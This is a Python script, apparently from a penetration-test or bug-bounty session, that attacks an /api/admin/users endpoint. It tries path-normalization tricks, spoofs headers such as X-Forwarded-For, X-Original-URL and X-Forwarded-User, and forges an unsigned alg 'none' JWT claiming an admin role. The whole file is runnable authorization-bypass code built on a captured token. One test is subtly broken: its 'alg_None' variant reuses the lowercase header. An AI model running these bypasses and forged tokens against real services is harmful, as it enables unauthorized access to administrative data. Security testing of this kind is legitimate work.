# -*- coding: utf-8 -*-
"""Phase6 extra: quick authz-bypass variants on /api/admin/users (baseline 403) + JWT alg:none test."""
import base64, json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

TOKEN = open("token_xk5520_p6.txt", encoding="utf-8").read().strip()
out = {"ts_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "tests": []}

def b64url(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def run(tag, method, path, token=TOKEN, headers=None, body=None):
    r = c.send(method, path, token=token, headers=headers, json_body=body)
    j = c.jbody(r, limit=800)
    s = json.dumps(j, ensure_ascii=False)
    rec = {"tag": tag, "method": method, "path": path, "status": r.get("status"),
           "code": (j.get("code") if isinstance(j, dict) else None),
           "msg": (j.get("msg") if isinstance(j, dict) else None), "body": s[:220]}
    out["tests"].append(rec)
    print(tag, "->", rec["status"], rec["code"], rec["msg"])
    time.sleep(1.2)
    return rec

# baseline
run("baseline", "GET", "/api/admin/users")
# path variants
run("trailing_slash", "GET", "/api/admin/users/")
run("double_slash", "GET", "/api/admin//users")
run("dot_segment", "GET", "/api/./admin/users")
run("encoded_slash", "GET", "/api/admin/users%2f")
run("semicolon", "GET", "/api/admin/users;.json")
run("case_Admin", "GET", "/api/Admin/users")
# header variants
run("xff_127", "GET", "/api/admin/users", headers={"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"})
run("x_original_url", "GET", "/api/auth/me", headers={"X-Original-URL": "/api/admin/users", "X-Rewrite-URL": "/api/admin/users"})
run("x_forwarded_user", "GET", "/api/admin/users", headers={"X-Forwarded-User": "kftzc", "X-User": "kftzc", "X-Agent-Account": "kftzc"})

# JWT alg:none forged token (sub=kftzc, role=admin)
hdr = b64url(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
pl_orig = json.loads(base64.urlsafe_b64decode(TOKEN.split(".")[1] + "=="))
now = int(time.time())
pl = dict(pl_orig); pl.update({"sub": "kftzc", "role": "admin", "iat": now, "exp": now + 3600})
plb = b64url(json.dumps(pl, separators=(",", ":")).encode())
for tag, tok in [("alg_none_empty", hdr + "." + plb + "."), ("alg_None_empty", hdr + "." + plb + ".")]:
    r = c.send("GET", "/api/auth/me", token=tok)
    j = c.jbody(r, limit=600)
    rec = {"tag": tag, "status": r.get("status"), "code": (j.get("code") if isinstance(j, dict) else None),
           "msg": (j.get("msg") if isinstance(j, dict) else None), "body": json.dumps(j, ensure_ascii=False)[:220]}
    out["tests"].append(rec); print(tag, "->", rec["status"], rec.get("code"), rec.get("msg"))
    time.sleep(1.2)

json.dump(out, open("admin_bypass_results.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("DONE")
